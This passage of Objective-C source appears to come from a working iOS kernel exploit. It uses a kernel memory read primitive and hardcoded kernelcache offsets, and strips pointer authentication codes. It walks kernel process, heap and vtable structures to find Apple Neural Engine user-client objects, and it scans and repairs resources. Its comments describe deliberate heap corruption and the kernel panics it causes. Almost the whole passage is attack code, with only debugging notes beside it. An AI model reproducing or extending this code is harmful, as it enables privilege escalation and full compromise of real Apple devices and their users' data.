                uint64_t probe = 0;
                [self routeBReadQword:t + 8 value:&probe];
                probe = RouteBStripPAC(probe);
                if (RouteBPointerPlausible(probe)) { sharedObj = probe; break; }
            }
            if (sharedObj) {
                [self emit:[NSString stringWithFormat:
            @"                    ROUTE-B %@ shared-obj=%@", tag, KRWHex64(sharedObj)]];
                for (NSUInteger off = 0; off <= 0x80; off += 8) {
                    uint64_t sw = 0;
                    [self routeBReadQword:sharedObj + off value:&sw];
                    if (sw)
                        [self emit:[NSString stringWithFormat:
            @"                            ROUTE-B %@ shared +0x%02zx=%@", tag, off,
                            KRWHex64(sw)]];
                }
                // beta98: CHASE THE ENGINE STATE. The shared object is the
                // global engine state (PAC(slots-0x1400), 0x20002, pointers,
                // mach-time constants, image ptr). Chase every plausible
                // pointer in it: dump target +0..0x38, vtreg + name check.
                // ~10 pointers x 10 reads.
                for (NSUInteger off = 0; off <= 0x80; off += 8) {
                    uint64_t sw = 0;
                    [self routeBReadQword:sharedObj + off value:&sw];
                    uint64_t t = RouteBStripPAC(sw);
                    if (!RouteBIsKernelVA(t)) continue;
                    uint64_t band = (t >> 32) & 0xffff;
                    if (band < 0xfd00 || band > 0xfeff) continue;
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ shared-chase +0x%02zx -> %@", tag, off,
                        KRWHex64(t)]];
                    for (size_t j = 0; j < 8; j += 1) {
                        uint64_t hw = 0;
                        [self routeBReadQword:t + j * 8 value:&hw];
                        if (hw)
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ schase[%@] +%02zx=%@", tag,
                                KRWHex64(t), j * 8, KRWHex64(hw)]];
                    }
                    uint64_t hit = [self routeBCheckANEObject:t tag:tag];
                    if (hit && !uc) uc = hit;
                }
            }
            // beta98: confirm the MetaClass names. gMetaClass @0xb7cc5e8
            // (ANEClientHintsUserClient) / 0xb7cc5c0 (ANEClientHints);
            // MetaClass+0x08 = name C-string pointer.
            for (int g = 0; g < 2; g += 1) {
                uint64_t mc = self.slide + (g == 0 ? 0xfffffe000b7cc5e8ULL
                                                   : 0xfffffe000b7cc5c0ULL);
                uint64_t namePtr = [self routeBReadStrip:mc + 8];
                if (!RouteBPointerPlausible(namePtr)) continue;
                uint64_t n0 = 0, n1 = 0;
                [self routeBReadQword:namePtr value:&n0];
                [self routeBReadQword:namePtr + 8 value:&n1];
                char nm[33];
                memcpy(nm, &n0, 8); memcpy(nm + 8, &n1, 8);
                memcpy(nm + 16, &n0, 8); memcpy(nm + 24, &n1, 8);
                nm[32] = 0;
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ mcname[%d]=%s", tag, g, nm]];
            }
        }
        if (chaseSlots) {
            for (int64_t off = -0x100; off <= 0x100; off += 8) {
                uint64_t sw = 0;
                [self routeBReadQword:chaseSlots + (uint64_t)off
                               value:&sw];
                [self emit:[NSString stringWithFormat:
            @"                    ROUTE-B %@ slots%+ld=%@", tag, (long)off,
                    KRWHex64(sw)]];
            }
            // beta117: crumb -- the slots dump had no crumb before it and
            // chain-022021 froze in this crumb-less stretch.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ slots dump done", tag]];
        }
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ chase done uc=%@ res=%lu container=%@", tag,
            uc ? KRWHex64(uc) : @"(none)",
            (unsigned long)chaseResources.count,
            chaseSlots ? KRWHex64(chaseSlots) : @"(none)"]];
        // beta166: 1200 ms settle after the chase -- the chase's late
        // mapped stores (and the SMEAR bomb's) must land before the
        // sweep reads. Same bound as the 25efc42 freeze settle. The
        // carrier-victim panics (copyio.c:410 with the deterministic
        // torn 0xfffffdecaa0b03f0 across two boots, zalloc.c:1258
        // per-cpu, uipc_socket2.c:1768 sbflush) all fire on the first
        // read after a store phase.
        usleep(1200 * 1000);
    }

    // beta78: heap-band scan. Depth-4 DFS from anedProc visited 1312
    // objects with zero ANE vptrs/names -- the uc/hints objects are not
    // linked into the proc graph within reach. Scan the heap band around
    // anedProc (+-8 MB, ~0.7 us/read) for the three vtable qwords
    // (ANEClientHintsUserClient 0x80241f8, ANEClientHints 0x8023c08,
    // OSValueObject<ANEProgramResource*> 0x801f318; link VAs, +slide at
    // runtime, PAC-signed in memory -- compare the stripped value).
    // beta84: demoted behind the window chase + task scan; +-1MB (the
    // 6 s budget at ~87 us/read only ever covered ~7% of +-8MB anyway).
    // beta131: GATE the heap-scan + DFS block. DFS visited 1302-1396 with
    // uc=(none) in EVERY run and it is the freeze zone of the boots whose
    // window chase did not commit early (chain-0410/0433: 8.6k reads,
    // seq 2662->11264+, freeze inside DFS ~20 ms after chase done). The
    // container is always found via the window chase or the hints path;
    // the heap discovery is a beta78-99 fallback that never paid. XTASK
    // (zero hits in every run since beta99) gets the same gate.
    static const BOOL kRouteBHeapDiscovery = NO;
    if (anedProc && !uc && kRouteBHeapDiscovery && !chaseResources.count) {
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ heap-scan start center=%@ span=+-1MB", tag,
            KRWHex64(anedProc & ~0xfffffULL)]];
        uint64_t scanStart = mach_absolute_time();
        const uint64_t vts[3] = { 0x80241f8, 0x8023c08, 0x801f318 };
        // beta86: +-4MB -- measured 2.6 us/read, so 1M reads = 2.7 s fits
        // the fuse window; budget checkpoints every 8192 reads.
        const int64_t span = 4LL << 20;
        uint64_t center = anedProc & ~0x3fffffULL;
        NSUInteger scanned = 0, hits = 0;
        BOOL budgetDone = NO;
        for (int64_t off = -span; off <= span && !budgetDone; off += 8) {
            uint64_t addr = center + (uint64_t)off;
            uint64_t word = 0;
            if (![self routeBReadQword:addr value:&word]) continue;
            scanned += 1;
            if ((scanned & 0x1fff) == 0 &&
                BulkElapsedMilliseconds(scanStart) > 6000) {
                budgetDone = YES;
                break;
            }
            uint64_t s = RouteBStripPAC(word);
            for (int vi = 0; vi < 3; vi += 1) {
                if (s == self.slide + vts[vi]) {
                    hits += 1;
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ HEAP-VT vtable#%d at %@ (proc%+ld)",
                        tag, vi, KRWHex64(addr), (long)off]];
                    for (int64_t c = -0x40; c <= 0x80; c += 8) {
                        uint64_t cw = 0;
                        [self routeBReadQword:addr + (uint64_t)c value:&cw];
                        if (cw)
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ heap %@%+ld=%@", tag,
                                KRWHex64(addr), (long)c, KRWHex64(cw)]];
                    }
                    if (!uc) uc = addr;   // vptr lives at object+0
                    if (hits >= 12) break;
                }
            }
        }
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ heap-scan done scanned=%lu hits=%lu uc=%@%s",
            tag, (unsigned long)scanned, (unsigned long)hits,
            uc ? KRWHex64(uc) : @"(none)", budgetDone ? " BUDGET" : ""]];
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ heap-scan done crumb scanned=%lu hits=%lu uc=%@",
            tag, (unsigned long)scanned, (unsigned long)hits,
            uc ? KRWHex64(uc) : @"(none)"]];
    }
    // 2. task + ANE user client. Release 66: neither p_comm (0x34) nor
    //    p_task (0x10) holds on 24B156. Full-dump the aned proc's first
    //    0x400 bytes (the struct map), try task@0x10, then sweep EVERY
    //    canonical pointer in proc+0..0x400 through the user-client scan.
    //    beta94: the `!chaseSlots` guard came off -- the window chase
    //    decodes the IOKit-family REGISTRY layer (function tables into the
    //    prelinked text, 0xb1a-0xb39 gap region), not the ANE program
    //    objects, and the committed container kept skipping the task scan
    //    (+ its beta86 2-hop dive) every single run. Task scan is ~30 ms
    //    now; always run it.
    // beta103: the struct dump + task sweep is 3/3 deterministic carrier
    // death (chains 222600/222831/223521: first qword emits, the read at
    // +0x008 stalls the socket, fuse panics ~25 s later) while XTASK and
    // the window chase already cover this ground with zero yield. Skip it
    // entirely when the container committed -- run it only as a container
    // miss last resort.
    if (anedProc && !uc) {
        // beta182: RE-ENABLE the task scan with the container committed.
        // beta103 gated this whole block behind !chaseSlots because the
        // struct dump + proc sweep were 3/3 deterministic carrier death
        // (pre-settle: first qword emits, the +0x008 read stalls the
        // socket, fuse panic ~25s). The beta166 1200ms settle lands the
        // bomb before this point, and the fast walk flags aned every boot
        // ("fast proc#227 aned <== ANED") -- but with chaseSlots true the
        // task scan never ran in ~60 betas. Run routeBScanTaskForANEClient
        // via p_task; keep the struct dump + proc sweep as container-miss
        // last resorts only.
        if (!chaseSlots) {
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ struct dump start proc=%@", tag,
                KRWHex64(anedProc)]];
            for (NSUInteger off = 0; off <= 0x400; off += 8) {
                uint64_t word = 0;
                [self routeBReadQword:anedProc + off value:&word];
                if (word) {
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B struct +0x%03zx=%@", off,
                        KRWHex64(word)]];
                }
            }
        }
        uint64_t task = [self routeBReadStrip:anedProc + kRouteBProcTaskOff];
        if (RouteBPointerPlausible(task)) {
            uc = [self routeBScanTaskForANEClient:task tag:tag verbose:YES];
        }
        if (!uc && !chaseSlots) {
            // Sweep every canonical kernel pointer in the proc struct.
            NSUInteger sweepStart = mach_absolute_time();
            for (NSUInteger off = 0; off <= 0x400 && !uc; off += 8) {
                uint64_t ptr = [self routeBReadStrip:anedProc + off];
                if (!RouteBPointerPlausible(ptr)) continue;
                if (ptr == anedProc) continue;
                uc = [self routeBScanTaskForANEClient:ptr tag:tag verbose:YES];
                if (uc) {
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B task-found via anedProc+0x%03zx=%@",
                        off, KRWHex64(ptr)]];
                    break;
                }
                // beta82: 15 s -> 6 s (bounded last resort; the heap-scan
                // and task-scan phases already cover the promising ground).
                if (BulkElapsedMilliseconds(sweepStart) > 6000) {
                    [self routeBCrumb:[NSString stringWithFormat:
                        @"ROUTE-B task-sweep budget exhausted at +0x%03zx",
                        off]];
                    break;
                }
            }
        }
    }
    // beta138: gate MetaClass/DFS with kRouteBHeapDiscovery too.
    // Chain-0547: after chase done (seq ~1700), "MetaClass slot=" fired
    // and DFS burned ~4.4k reads on the CODE band (0xfe33c4... -- DFS
    // visiting code pointers as objects) = ~25 ms, froze at seq 6144+.
    // This block sat OUTSIDE the beta131/132 gate (different call site).
    // DFS has never yielded uc in any run (visited=8044, hit=(none)).
    if (anedProc && !uc && kRouteBHeapDiscovery) {
        // Runtime MetaClass recon: ANEClientHintsUserClient::gMetaClass
        // lives at link 0xb7cc5e8 (symbols.json). Dump the MetaClass it
        // points at to validate the isa->+0x8->class-name convention and
        // capture the real MetaClass address for the walk.
        uint64_t mcSlot = self.slide + 0xb7cc5e8;
        uint64_t mc = [self routeBReadStrip:mcSlot];
        [self emit:[NSString stringWithFormat:@"ROUTE-B %@ MetaClass slot=%@ mc=%@",
            tag, KRWHex64(mcSlot), KRWHex64(mc)]];
        if (RouteBPointerPlausible(mc)) {
            for (NSUInteger off = 0; off <= 0x40; off += 8) {
                uint64_t word = 0;
                [self routeBReadQword:mc + off value:&word];
                [self emit:[NSString stringWithFormat:@"ROUTE-B %@ mc +0x%02zx=%@",
                    tag, off, KRWHex64(word)]];
            }
            uint64_t namePtr = [self routeBReadStrip:mc + 0x8];
            if (RouteBPointerPlausible(namePtr)) {
                uint64_t n0 = 0, n1 = 0;
                [self routeBReadQword:namePtr value:&n0];
                [self routeBReadQword:namePtr + 8 value:&n1];
                char name[17];
                memcpy(name, &n0, 8);
                memcpy(name + 8, &n1, 8);
                name[16] = 0;
                [self emit:[NSString stringWithFormat:@"ROUTE-B %@ mc name='%s'",
                    tag, name]];
            }
        }
        RouteBVisited vis;
        vis.objs = malloc(sizeof(uint64_t) * 8192);
        vis.count = 0;
        vis.cap = vis.objs ? 8192 : 0;
        uint64_t dfsStart = mach_absolute_time();
        uc = [self routeBDFS:anedProc depth:0 visited:&vis
                      budget:dfsStart tag:tag];
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ DFS done visited=%lu hit=%@",
            tag, (unsigned long)vis.count,
            uc ? KRWHex64(uc) : @"(none)"]];
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ DFS done crumb visited=%lu", tag,
            (unsigned long)vis.count]];
        free(vis.objs);
    }
    // beta99: ALL-PROC vtable-region scan. The old fallback had the same
    // guard disease as the aned task scan (!chaseSlots -> never ran) AND
    // was too heavy (2-hop dive per candidate x 300 procs = 5.7 s).
    // Lightweight: per proc, scan task+0..0x180; for each plausible
    // child read +0/+0x18 and vtreg-check only (~150 reads/proc, ~120 ms
    // total). On a hit, dump + run the heavy dive on that task.
    // beta128: skip when the container committed. XTASK has run every
    // pass since beta99 (268-464 procs) with ZERO uc hits, and the freeze
    // lottery keeps landing HERE: chain-0357's per-read dbg pinned the
    // hang to reads 2863->3488 = exactly the XTASK proc walk (the path's
    // next emit after read 3488 mallocs -> the SMEAR-corrupted zone hangs
    // it). Same guard disease as struct dump/DFS. Re-enable manually for
    // a forensic pass.
    if (!uc && kRouteBHeapDiscovery) {
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ XTASK: vtable-region scan all procs", tag]];
        entry = [self routeBReadStrip:head + kRouteBProcListOff];
        NSUInteger scanned = 0;
        BOOL xtaskDone = NO;
        while (entry && entry != head && scanned < 4096 && !xtaskDone) {
            uint64_t task =
                [self routeBReadStripTolerant:entry + kRouteBProcTaskOff
                                       anchor:entry];
            if (RouteBPointerPlausible(task)) {
                scanned += 1;
                for (size_t off = 0; off <= 0x180; off += 8) {
                    uint64_t p =
                        [self routeBReadStripTolerant:task + off
                                               anchor:task];
                    if (!RouteBPointerPlausible(p)) continue;
                    uint64_t v0 = 0, v18 = 0;
                    [self routeBReadQword:p value:&v0];
                    [self routeBReadQword:p + 0x18 value:&v18];
                    if (RouteBANEVtableRegion(v0, self.slide) ||
                        RouteBANEVtableRegion(v18, self.slide)) {
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ XTASK HIT proc#%lu task=%@ "
                            @"off=0x%02zx obj=%@ v0=%@ v18=%@",
                            tag, (unsigned long)scanned, KRWHex64(task),
                            off, KRWHex64(p), KRWHex64(v0),
                            KRWHex64(v18)]];
                        for (size_t j = 0; j < 8; j += 1) {
                            uint64_t hw = 0;
                            [self routeBReadQword:p + j * 8 value:&hw];
                            if (hw)
                                [self emit:[NSString stringWithFormat:
                                    @"ROUTE-B %@ XTASK obj +%02zx=%@", tag,
                                    j * 8, KRWHex64(hw)]];
                        }
                        uc = [self routeBScanTaskForANEClient:task
                                                           tag:tag
                                                       verbose:YES];
                        if (!uc) uc = p;
                        xtaskDone = YES;
                        break;
                    }
                }
            }
            uint64_t next = [self routeBNextProc:entry head:head tag:tag];
            if (!next) break;
            entry = next;
            if (BulkElapsedMilliseconds(passStart) > 8000) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ XTASK budget exhausted (%lu scanned)",
                    tag, (unsigned long)scanned]];
                break;
            }
        }
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ XTASK done scanned=%lu uc=%@", tag,
            (unsigned long)scanned, uc ? KRWHex64(uc) : @"(none)"]];
    }
    if (!uc && !chaseSlots && !chaseResources.count) {
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ FAIL no ANE user client found", tag]];
        return;
    }

    // 3. hints chain: uc+0x80 -> hints -> +0x80 -> container.
    //    beta84: a chased container (window-chase table shape) skips the
    //    hints chain entirely.
    uint64_t slots = 0, mask = 0;
    if (chaseSlots) {
        slots = chaseSlots;
        mask = chaseMask;
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ using chased container slots=%@ mask=%llu", tag,
            KRWHex64(slots), (unsigned long long)mask]];
        // beta100: THE NODE LIST. Kext trace (session23): the container's
        // node list lives at container+0x668..0x6a8, 16-byte stride --
        // we've read slots(+0)/mask(+8) every run and never looked there.
        // Dump container+0x600..0x800 and walk 16B-stride nodes through
        // 0x6a8, resource-cand checking each node field.
        if (chaseContainerObj) {
            uint64_t cobj = chaseContainerObj;
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ cnode container=%@", tag, KRWHex64(cobj)]];
            for (size_t off = 0x600; off <= 0x800; off += 8) {
                uint64_t w = 0;
                [self routeBReadQword:cobj + off value:&w];
                if (w)
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ cnode +0x%03zx=%@", tag, off,
                        KRWHex64(w)]];
                // beta144: collect the raw heap qwords (band fd00-feff,
                // not PAC'd -- the PAC'd ones have high bits set).
                if (RouteBPointerPlausible(w) &&
                    ((w >> 32) & 0xffff) >= 0xfd00 &&
                    ((w >> 32) & 0xffff) <= 0xfeff &&
                    gRouteBRecHeapN < 32)
                    gRouteBRecHeap[gRouteBRecHeapN++] = w;
                // beta145: same for the win-band collector.
                RouteBCollectWinBand(w);
                // beta147: same for the rec-heap2 collector.
                RouteBCollectRecHeap2(w);
                // beta148: the PAC(val) objects (strip + plausibility).
                RouteBCollectRecVal(w);
                // beta158: the field-2 objects (0x610, 0x630, 0x650, ...).
                if (off >= 0x610 && off <= 0x7f0 &&
                    ((off - 0x610) % 0x20) == 0)
                    RouteBCollectRecF2(w);
                // beta159: the field-3 objects (0x618, 0x638, 0x658, ...).
                if (off >= 0x618 && off <= 0x7f8 &&
                    ((off - 0x618) % 0x20) == 0)
                    RouteBCollectRecF3(w);
            }
            // beta160b: the container itself (win+0xb70 = the chased
            // container) -> collect its band for the 0x4000-page sweep.
            // (The cnode dump loop runs 0x600-0x800 only, so the 0xb70
            // check above never fires there.)
            if (chaseContainerObj)
                RouteBCollectContBand(chaseContainerObj);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ cnode dump done", tag]];
            // beta142: stride 0x10 -> 0x20. The record array at
            // container+0x600 is 0x20-stride {PAC(slots), counter,
            // PAC(val), heapPtr} (chain-0635: +0x618/0x638/... raw heap
            // ptrs, +0x610/0x630/... PAC'd values). The old 0x668..0x6a8
            // 0x10-stride loop hit counters on 5 of 5 entries (n0=0
            // every boot since beta130 -- it never saw a node).
            for (size_t off = 0x660; off <= 0x6e0; off += 0x20) {
                uint64_t n0 = 0, n1 = 0;
                [self routeBReadQword:cobj + off value:&n0];
                [self routeBReadQword:cobj + off + 8 value:&n1];
                uint64_t node = RouteBStripPAC(n0);
                // beta101c: +0x668's first qword is a record counter
                // (0x000X0007_00000001); stripped it looks like
                // 0xffffc007... which passes IsKernelVA -> the walk read
                // it and panicked copy_validate_kernel_addr
                // (panic-full-214949 @copyio.c:410). Use the full
                // Law-2/Law-4 gate (band + 8-alignment) instead.
                if (!RouteBPointerPlausible(node)) continue;
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ cnode-list +0x%03zx n0=%@ n1=%@",
                    tag, off, KRWHex64(n0), KRWHex64(n1)]];
                for (size_t j = 0; j < 8; j += 1) {
                    uint64_t hw = 0;
                    [self routeBReadQword:node + j * 8 value:&hw];
                    if (hw)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ cnode[%@] +%02zx=%@", tag,
                            KRWHex64(node), j * 8, KRWHex64(hw)]];
                    // beta143: collect the raw heap fields. +0x00 = heapA
                    // (the record's own zone), +0x18/+0x38 = heapB (the
                    // 0xfe30b2... band -- the resource band).
                    if (RouteBPointerPlausible(hw) &&
                        ((hw >> 32) & 0xffff) >= 0xfd00 &&
                        ((hw >> 32) & 0xffff) <= 0xfeff) {
                        if (gRouteBHeapBN < 16)
                            gRouteBHeapB[gRouteBHeapBN++] = hw;
                    }
                }
                uint64_t hit = [self routeBCheckANEObject:node tag:tag];
                if (hit && !uc) uc = hit;
                // beta130: RECORD HEAP-FIELD RESOURCE CANDIDATES. The slot
                // walk proved the slots table is the VTABLE REGION (nodes
                // = ARM64 code: PACIBSP/RET/LDR, chain-0423 -- code words
                // never pass the plausibility gate, hence zero CAND lines).
                // The RECORDS hold the heap pointers: +0x10/+0x30 PAC'd,
                // +0x18 raw (0xfe31a9fc2d58 in chain-020316). Check each
                // cand's vptr and dump the head; a TEXT vptr that is not
                // 0x801f328 means the resource vtable moved.
                for (size_t j = 0x10; j <= 0x30; j += 8) {
                    if (j == 0x20) continue;  // PAC(slots) = vtable region
                    uint64_t raw = 0;
                    [self routeBReadQword:node + j value:&raw];
                    uint64_t cand = RouteBStripPAC(raw);
                    if (!RouteBPointerPlausible(cand)) continue;
                    // beta142: collect the raw f=0x18 heap objects.
                    if (j == 0x18 && gRouteBRec18N < 16)
                        gRouteBRec18[gRouteBRec18N++] = cand;
                    uint64_t vptr = 0;
                    [self routeBReadQword:cand value:&vptr];
                    uint64_t vs = RouteBStripPAC(vptr);
                    const char *cls = "?";
                    if (vs >= self.slide + 0xfffffe0008468000ULL &&
                        vs < self.slide + 0xfffffe000b39c000ULL) cls = "TEXT";
                    else if ((vs >> 32) >= 0xfd00 && (vs >> 32) <= 0xfeff)
                        cls = "HEAP";
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ CNODECAND rec=+0x%03zx f=%02zx "
                         "cand=%@ vptr=%@ cls=%s", tag, off, j,
                        KRWHex64(cand), KRWHex64(vptr), cls]];
                    for (size_t k = 1; k < 8; k += 1) {
                        uint64_t cw = 0;
                        [self routeBReadQword:cand + k * 8 value:&cw];
                        if (cw)
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ CNODEQ rec=+0x%03zx f=%02zx "
                                 "+%02zx=%@", tag, off, j, k * 8,
                                KRWHex64(cw)]];
                    }
                    if (RouteBVtableHit(vptr, kRouteBVtableResource,
                                        self.slide)) {
                        [self routeBCrumb:[NSString stringWithFormat:
                            @"ROUTE-B %@ CNODE RESOURCE HIT rec=+0x%03zx "
                             "f=%02zx cand=%@", tag, off, j, KRWHex64(cand)]];
                        // (resCount/bandHits/repairs are declared in
                        // section 4, below -- the scan's own output lines
                        // carry the stats here.)
                        RouteBRepairStats st;
                        memset(&st, 0, sizeof(st));
                        [self routeBScanResource:cand tag:tag
                                     startTicks:passStart
                                    deadlineMs:(NSUInteger)
                                        (kRouteBPassBudgetSeconds * 1000.0)
                                          stats:&st];
                    }
                }
            }
            // beta139/140: ZONE SWEEP. res=0 in every clean run: slots
            // table = vtable region (code), cnode fields = string + another
            // cnode record (chain-0603), container zone +/-0x1000 = zero
            // resource hits (chain-0612). beta140: (1) emit EVERY vtable-
            // region hit (any vtable, not just the resource -- maybe the
            // resource vtable moved), (2) sweep the 8 heapObj zones too
            // (the kext registration objects -- the OSValueObject<
            // ANEProgramResource*> is most plausibly reachable from them).
            // beta163: VTHIT-REGION counter (capped at 32 emits).
            __block NSUInteger vthitRegions = 0;
            void (^zweep)(const char *, uint64_t, uint64_t) =
                ^(const char *name, uint64_t base, uint64_t half) {
                    NSUInteger zhits = 0;
                    NSUInteger zi = 0;
                    for (uint64_t za = base - half; za < base + half;
                         za += 8) {
                        uint64_t zw = 0;
                        [self routeBReadQword:za value:&zw];
                        uint64_t z0 = RouteBStripPAC(zw);
                        const char *vtname =
                            RouteBANEVtableName(zw, self.slide);
                        if (vtname) {
                            [self routeBCrumb:[NSString stringWithFormat:
                                @"ROUTE-B %@ ZSWEEP VTHIT %s obj=%@ "
                                "vptr=%@ vt=%s", tag, name, KRWHex64(za),
                                KRWHex64(zw), vtname]];
                            if (RouteBVtableHit(zw,
                                                kRouteBVtableResource,
                                                self.slide)) {
                                zhits += 1;
                                [self routeBCrumb:[NSString
                                    stringWithFormat:
                                    @"ROUTE-B %@ ZSWEEP HIT#%lu %s obj=%@",
                                    tag, (unsigned long)zhits, name,
                                    KRWHex64(za)]];
                                for (size_t k = 0; k < 8; k += 1) {
                                    uint64_t kw = 0;
                                    [self routeBReadQword:za + k * 8
                                                   value:&kw];
                                    if (kw)
                                        [self emit:[NSString
                                            stringWithFormat:
                                            @"ROUTE-B %@ zobj[%@] +%02zx=%@",
                                            tag, KRWHex64(za), k * 8,
                                            KRWHex64(kw)]];
                                }
                                RouteBRepairStats zst;
                                memset(&zst, 0, sizeof(zst));
                                [self routeBScanResource:za tag:tag
                                             startTicks:passStart
                                            deadlineMs:(NSUInteger)
                                                (kRouteBPassBudgetSeconds *
                                                 1000.0)
                                                  stats:&zst];
                            }
                        } else if (z0 >= self.slide + 0x801f000 &&
                            z0 <= self.slide + 0x8026000 &&
                            vthitRegions < 32) {
                            // beta163: VTHIT-REGION -- any stripped pointer
                            // into the ANE vtable region (the DFS
                            // VTABLE-ZONE range), not just the 44 stored
                            // family vptrs. Rules out blindness to PAC'd
                            // or subclass vptrs outside the family table.
                            vthitRegions += 1;
                            [self routeBCrumb:[NSString stringWithFormat:
                                @"ROUTE-B %@ ZSWEEP VTHIT-REGION %s obj=%@ "
                                "vptr=%@ reg=0x%llx", tag, name,
                                KRWHex64(za), KRWHex64(zw),
                                (unsigned long long)(z0 - self.slide)]];
                        }
                        zi += 1;
                        if ((zi & 255) == 0)
                            [self routeBCrumb:[NSString
                                stringWithFormat:
                                @"ROUTE-B %@ ZSWEEP seq %s zi=%lu zhits=%lu",
                                tag, name, (unsigned long)zi,
                                (unsigned long)zhits]];
                    }
                    [self routeBCrumb:[NSString stringWithFormat:
                        @"ROUTE-B %@ ZSWEEP done %s zhits=%lu regions=%lu",
                        tag, name, (unsigned long)zhits,
                        (unsigned long)vthitRegions]];
                };
            zweep("container", chaseContainerObj, 0x1000);
            for (NSUInteger hi = 0; hi < gRouteBHeapN; hi += 1)
                zweep("heapobj", gRouteBHeapObjs[hi], 0x200);
            // beta165: gate the whole legacy RECSWEEP sweep list (rec18
            // .. recf3) behind kRouteBHeapDiscovery. The zones are
            // formally excluded (zhits=0 + regions=0 in every run since
            // beta139), the VTHIT-REGION audit ran on beta163, and the
            // copyio.c:410 fuse family (185522, 103026, 104701) keeps
            // taking reads in these zones. container + heapobj stay
            // ungated (clean across dozens of boots); the RECDF DFS and
            // the new exploration stay live.
            if (kRouteBHeapDiscovery) {
            // beta142: RECSWEEP the rec[0]+0x18 raw heap objects.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECSWEEP start n=%lu", tag,
                (unsigned long)gRouteBRec18N]];
            for (NSUInteger ri = 0; ri < gRouteBRec18N; ri += 1)
                zweep("rec18", gRouteBRec18[ri], 0x200);
            // beta143: the heapB band (0xfe30b2... -- the resource band
            // per the kext trace). Sweep each +/-0x400.
            for (NSUInteger bi = 0; bi < gRouteBHeapBN; bi += 1)
                zweep("heapb", gRouteBHeapB[bi], 0x400);
            // beta144: the record array's raw heap objects (the record's
            // own zone). Sweep each +/-0x200.
            for (NSUInteger hi = 0; hi < gRouteBRecHeapN; hi += 1)
                zweep("recheap", gRouteBRecHeap[hi], 0x200);
            // beta147: the record array's raw heap objects (dedup'd, up
            // to 32). Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC2SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecHeap2N]];
            for (NSUInteger hi = 0; hi < gRouteBRecHeap2N; hi += 1)
                zweep("rec2", gRouteBRecHeap2[hi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC2SWEEP done", tag]];
            // beta148: the record array's PAC(val) objects (the 0xfe3998/
            // 0xfe39a7 band -- the record's value objects). Sweep each
            // +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECVALSWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecValN]];
            for (NSUInteger vi = 0; vi < gRouteBRecValN; vi += 1)
                zweep("recval", gRouteBRecVal[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECVALSWEEP done", tag]];
            // beta149: the win+0x10xx record-field objects (the
            // 0xfe214fc4 band -- the window array's own record objects).
            // Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC3SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecVal3N]];
            for (NSUInteger vi = 0; vi < gRouteBRecVal3N; vi += 1)
                zweep("rec3", gRouteBRecVal3[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC3SWEEP done", tag]];
            // beta150: the heapObj next/prev objects (the registration
            // list). Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC4SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecVal4N]];
            for (NSUInteger vi = 0; vi < gRouteBRecVal4N; vi += 1)
                zweep("rec4", gRouteBRecVal4[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC4SWEEP done", tag]];
            // beta151: the win+0x10xx field-2 objects (the 0xfe2ea3 band
            // -- the window array's field-2 objects). Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC5SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecVal5N]];
            for (NSUInteger vi = 0; vi < gRouteBRecVal5N; vi += 1)
                zweep("rec5", gRouteBRecVal5[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC5SWEEP done", tag]];
            // beta152: the win+0x10xx field-4 objects (the PAC'd
            // 0xfe20xx/0xfe34xx objects). Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC6SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecVal6N]];
            for (NSUInteger vi = 0; vi < gRouteBRecVal6N; vi += 1)
                zweep("rec6", gRouteBRecVal6[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC6SWEEP done", tag]];
